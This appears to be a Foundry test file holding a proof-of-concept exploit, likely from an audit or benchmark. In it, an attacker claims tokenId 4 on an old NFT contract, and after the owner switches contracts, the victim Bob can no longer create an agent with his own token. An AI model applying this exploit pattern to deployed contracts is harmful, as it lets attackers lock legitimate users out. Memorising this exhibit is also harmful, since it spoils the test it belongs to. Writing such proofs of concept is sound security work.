// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L08_r1 is ExhibitHarness {
    MockERC721 oldNFT;
    MockERC721 newNFT;
    address attacker = address(0xA77AC);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _victim(bob);
        _protocol(address(blueprint));

        oldNFT = new MockERC721();
        newNFT = new MockERC721();

        // Setup: NFT contract is new; Bob owns tokenId 4 and 5 on new contract
        blueprint.setNFTContractAddress(address(newNFT));
        newNFT.mint(bob, 4);
        newNFT.mint(bob, 5);

        // Before probe: Bob legitimately creates an agent with tokenId 5 on new contract
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgent", address(blueprint), _createAgentData(bytes32(uint256(1)), 5));
        assertTrue(okBefore, "before probe failed");

        // Attacker marks tokenId 4 on old contract as Pickup
        oldNFT.mint(attacker, 4);
        blueprint.setNFTContractAddress(address(oldNFT));
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(3)), "proposal", address(0), "url", 4);

        // Owner switches payment NFT contract to new contract
        blueprint.setNFTContractAddress(address(newNFT));

        // After probe: Bob tries to create agent with tokenId 4 on new contract -> must revert
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgent", address(blueprint), _createAgentData(bytes32(uint256(2)), 4));
        assertFalse(okAfter, "after probe succeeded");
    }

    function _createAgentData(bytes32 pid, uint256 tokenId) internal pure returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            pid,
            "proposal",
            address(0),
            "url",
            tokenId
        );
    }
}
